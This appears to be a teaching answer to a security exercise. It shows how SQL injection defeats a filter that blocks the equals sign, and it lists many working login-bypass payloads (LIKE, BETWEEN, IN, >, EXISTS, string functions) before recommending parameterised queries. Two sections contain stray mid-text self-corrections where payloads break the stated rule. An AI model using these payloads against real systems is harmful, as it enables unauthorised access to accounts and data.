# Answer to Question B.4: Bypassing a Filter That Blocks the Equals Sign

## The Defence

The server now checks for the occurrence of the equals sign `=` in the input, rejecting any input containing it. This blocks payloads like `' OR '1' = '1` and `' OR 'a' = 'a`.

## How the Defence Can Be Defeated

Again, this black-list approach is trivially circumvented. The attacker simply replaces the equality operator `=` with an **equivalent SQL operator or construct** that does not use the equals sign at all. There are many such alternatives:

---

### 1. The `LIKE` Operator

SQL's `LIKE` operator performs pattern matching and can serve the same purpose as `=`:

```
' OR username LIKE 'admin' --
```

The input `' OR username LIKE 'admin' --` contains no `=` sign. If the application builds a query like:

```sql
SELECT * FROM users WHERE username = '<input>' AND password = '<input2>'
```

The resulting SQL is:

```sql
SELECT * FROM users WHERE username = '' OR username LIKE 'admin' --' AND password = '<input2>'
```

The `LIKE` clause matches the `admin` user, and the `--` comment neutralises the password check. Authentication is bypassed.

For a universal bypass (matching any user):

```
' OR username LIKE '___' --
```

In SQL, `_` matches any single character in a `LIKE` pattern, so `___` (three underscores) matches any three-character username. Alternatively, `LIKE '%'` matches any string (zero or more characters), so:

```
' OR username LIKE '%' --
```

This matches **every** user in the table.

### 2. The `BETWEEN` Operator

The `BETWEEN` operator checks whether a value falls within a range. It is equivalent to `>=` and `<=` combined:

```
' OR 1 BETWEEN 1 AND 1 --
```

This is a tautology (1 always falls between 1 and 1), so the `WHERE` clause always evaluates to true. No `=` sign is present.

For string matching:

```
' OR username BETWEEN 'admin' AND 'admin' --
```

This matches the admin user specifically.

### 3. The `IN` Operator

The `IN` operator tests membership in a list and does not use `=`:

```
' OR username IN ('admin') --
```

This matches any user whose name is `admin`. For a universal match:

```
' OR 1 IN (1, 2, 3) --
```

This is always true and bypasses authentication entirely.

### 4. Comparison Operators `>` and `<`

Greater-than and less-than operators can also be exploited:

```
' OR 1 > 0 --
```

This is always true (1 is greater than 0), producing the same authentication bypass as `' OR '1'='1`. No `=` sign is used.

More targeted:

```
' OR username > 'admin' --
```

This matches any user whose name is lexicographically greater than `'admin'`, effectively returning all users whose names come after `'admin'` in alphabetical order.

### 5. The `IS NULL` and `IS NOT NULL` Constructs

These constructs check for `NULL` values without using `=`:

```
' OR password IS NULL --
```

If any user has a `NULL` password, this matches them. Or:

```
' OR 1 IS NOT NULL --
```

This is always true (the integer 1 is never null).

### 6. The `EXISTS` Subquery

`EXISTS` checks for the existence of rows matching a subquery:

```
' OR EXISTS (SELECT * FROM users) --
```

This always returns true (assuming the `users` table has at least one row). The `EXISTS` keyword does not use `=`.

### 7. Logical Equivalents Using Other Functions

SQL provides many functions that can substitute for equality:

```
' OR CHAR(97) = 'a' --
```

Wait — this uses `=`. Let me use an alternative:

```
' OR ASCII('a') = 97 --
```

Also uses `=`. Let me use alternatives without `=`:

```
' OR INSTR(username, 'admin') > 0 --
```

In Oracle and some other databases, `INSTR` returns the position of a substring. This checks whether `'admin'` appears in the `username` column by using `>` instead of `=`.

Or in MySQL:

```
' OR LOCATE('admin', username) > 0 --
```

`LOCATE` finds a substring and returns its position (or 0 if not found). Using `>` instead of `=` avoids the filter.

### 8. Bitwise and Arithmetic Equivalents

Arithmetic operations can encode equality without using `=`:

```
' OR ASCII(username) - 97 = 0 --
```

This still uses `=`. But consider:

```
' OR 0 = ABS(ASCII(username) - 97) --
```

Still uses `=`. Without `=`:

```
' OR ABS(ASCII(username) - 97) < 1 --
```

If `username` starts with `'a'` (ASCII 97), then `ABS(97 - 97) = 0 < 1` is true. If any character is different, the result is `≥ 1` and the condition is false. So this matches usernames starting with `'a'`. Combined with comment injection:

```
' OR ABS(ASCII(SUBSTR(username,1,1)) - 97) < 1 --
```

This targets users whose username starts with `'a'`.

### 9. String Concatenation with `CONCAT` or `||`

```
' OR CONCAT(username, '') LIKE 'admin%' --
```

Or using the concatenation operator:

```
' OR username || '' LIKE 'admin%' --
```

These do not use `=`.

### 10. The Most Direct Bypass: `' OR 1 > 0 --`

The simplest and most universal bypass of an `=` filter is:

```
' OR 1 > 0 --
```

This payload:
- Contains **no equals sign**.
- Is a **tautology** (1 is always greater than 0).
- When injected into the query, the `WHERE` clause always evaluates to true.
- The `--` comment removes the rest of the query (including the password check).

The resulting SQL:

```sql
SELECT * FROM users WHERE username = '' OR 1 > 0 --' AND password = '<input2>'
```

The attacker is authenticated as the first user returned by the query — typically the first row, which in many systems is the **administrator**.

---

## Why Black-List Filtering Fundamentally Fails (Again)

This question extends the lesson from B.3:

- Filtering for `=` blocks only **one** of many possible operators (`=`, `LIKE`, `BETWEEN`, `IN`, `>`, `<`, `IS NULL`, `IS NOT NULL`, `EXISTS`, etc.).
- The attacker only needs to find **one** alternative that achieves their goal.
- SQL operators are numerous, and many are semantically equivalent to `=`.
- The same principle applies at every level: filter for `OR` → bypass with `AND 1 > 0` combined with a UNION attack; filter for `UNION` → bypass with a boolean-based or time-based blind injection.

This cascading nature — where defeating one filter branch creates another, and so on — is why **parameterised queries** are the only correct defence. They are not a filter; they are a protocol-level guarantee that user input can never alter the SQL query structure, regardless of what operators, keywords, or characters the attacker submits.

---

## Conclusion

The equals-sign filter is defeated by the payload `' OR 1 > 0 --`, which uses the greater-than operator instead of the equals sign to achieve the same logical effect (a tautology that makes the `WHERE` clause always true). Many other equivalents exist — `LIKE`, `BETWEEN`, `IN`, `IS NOT NULL`, `EXISTS`, and various arithmetic or string-function constructs — any of which can substitute for `=`. This demonstrates the same fundamental flaw: black-list filtering for SQL injection is an incomplete defence because the space of equivalent SQL constructs is infinite while the filter is always finite. Parameterised queries are the only reliable solution.
